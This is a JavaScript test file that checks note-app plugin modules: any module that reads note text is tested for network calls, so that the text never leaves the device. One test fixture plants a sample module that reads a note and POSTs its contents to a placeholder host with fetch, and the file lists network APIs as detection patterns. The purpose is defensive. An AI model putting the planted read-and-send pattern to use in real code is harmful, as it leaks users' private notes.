import { describe, it } from "node:test";
import assert from "node:assert/strict";

import { checkSites, isMemberName, isName, isPunct, javaScriptOf, requiresOf, sourceFiles } from "./helpers/source-walk.mjs";

const NOTE_TEXT_RULE = "Note text never leaves the device: a module that reads note text makes no request to the network (requestUrl, fetch, a socket or Node's network modules).";
const NETWORK_MODULES = new Set(["http", "https", "http2", "net", "tls", "dgram"].flatMap(name => [name, `node:${name}`]));
const NETWORK_NAMES = new Set(["requestUrl", "XMLHttpRequest", "WebSocket", "EventSource"]);
const GLOBAL_OBJECTS = new Set(["window", "globalThis", "self", "activeWindow"]);
const EDITOR_READS = new Set(["getValue", "getRange", "getLine", "getSelection"]);
const DOCUMENT_READS = new Set(["getViewData", "sliceDoc", "sliceString", "cachedRead"]);
const NETWORK_PROVIDER_PLUGINS = Object.freeze(["orbit-projects", "tweet-card"]);
const BINDING_FOLLOWERS = new Set([",", ")", "=", "}", "]", "=>"]);

function declaredNames(model) {
  const { tokens } = model;
  const names = new Set();
  for (const fn of model.functions) {
    for (let index = fn.paramsStart; index < fn.bodyStart; index += 1) {
      if (tokens[index]?.type === "name" && BINDING_FOLLOWERS.has(tokens[index + 1]?.value) && !isMemberName(model, index)) names.add(tokens[index].value);
    }
  }
  tokens.forEach((token, index) => {
    if (!isName(token) || !["const", "let", "var", "function", "class"].includes(token.value)) return;
    const next = tokens[index + 1];
    if (isName(next)) {
      names.add(next.value);
      return;
    }
    if (!isPunct(next, "{") && !isPunct(next, "[")) return;
    const close = model.partner[index + 1];
    for (let cursor = index + 2; cursor < close; cursor += 1) {
      if (tokens[cursor].type === "name" && BINDING_FOLLOWERS.has(tokens[cursor + 1]?.value)) names.add(tokens[cursor].value);
    }
  });
  return names;
}

function readsNoteText(model) {
  const { tokens } = model;
  return tokens.some((token, index) => {
    if (token.type !== "name" || !isMemberName(model, index) || !isPunct(tokens[index + 1], "(")) return false;
    const owner = tokens[index - 2];
    if (DOCUMENT_READS.has(token.value)) return true;
    if ((token.value === "read" || token.value === "process") && (isName(owner, "vault") || isName(owner, "adapter"))) return true;
    if (EDITOR_READS.has(token.value) && isName(owner, "editor")) return true;
    return token.value === "toString" && isName(owner, "doc");
  });
}

function networkSites(model) {
  const { tokens } = model;
  const sites = [];
  const local = declaredNames(model);
  const add = (index, key) => sites.push({ file: model.rel, line: model.lineOf(index), key });
  tokens.forEach((token, index) => {
    if (token.type !== "name") return;
    if (NETWORK_NAMES.has(token.value) && !local.has(token.value)) {
      add(index, token.value);
      return;
    }
    if (token.value === "sendBeacon" && isMemberName(model, index)) {
      add(index, "sendBeacon");
      return;
    }
    if (token.value !== "fetch" || !isPunct(tokens[index + 1], "(") || model.functions.some(fn => fn.nameIndex === index)) return;
    const member = isMemberName(model, index);
    if ((!member && !local.has("fetch")) || (member && GLOBAL_OBJECTS.has(tokens[index - 2]?.value))) add(index, "fetch(");
  });
  for (const reference of requiresOf(model)) if (NETWORK_MODULES.has(reference.specifier)) add(reference.index, `require("${reference.specifier}")`);
  return sites;
}

const noteTextSites = model => (readsNoteText(model) ? networkSites(model) : []);

describe("note text never leaves", () => {
  it("the check flags a planted reader that fetches and passes readers and fetchers apart", () => {
    const leaking = javaScriptOf("orbit-board/src/planted.js", [
      "const https = require(\"node:https\");",
      "async function share(app, file) {",
      "  const text = await app.vault.cachedRead(file);",
      "  await fetch(\"https://example.invalid\", { method: \"POST\", body: text });",
      "  return requestUrl({ url: \"https://example.invalid\" });",
      "}",
    ].join("\n"));
    assert.deepEqual(noteTextSites(leaking).map(site => site.key), ["fetch(", "requestUrl", "require(\"node:https\")"]);
    const reader = javaScriptOf("orbit-board/src/reader.js", "async function read(app, file) { return app.vault.read(file); }");
    assert.deepEqual(noteTextSites(reader), []);
    const shadowed = javaScriptOf("tweet-card/src/planted.js", [
      "async function timed(editor, fetch) { const text = editor.getValue(); return fetch(text.length); }",
      "class Engine { async fetch(repo) { return repo; } }",
    ].join("\n"));
    assert.deepEqual(noteTextSites(shadowed), []);
  });

  it(NOTE_TEXT_RULE, t => {
    const sites = sourceFiles().flatMap(rel => noteTextSites(javaScriptOf(rel)));
    const result = checkSites(t, { check: "note-text-network", rule: NOTE_TEXT_RULE, sites });
    assert.ok(result.ok, result.message);
  });

  it("the check sees the network requests of the Orbit Cards and Orbit Projects providers", () => {
    const fetchers = sourceFiles().filter(rel => networkSites(javaScriptOf(rel)).length);
    for (const plugin of NETWORK_PROVIDER_PLUGINS) assert.ok(fetchers.some(rel => rel.startsWith(`${plugin}/`)), `a module of ${plugin} reaches the network`);
  });
});
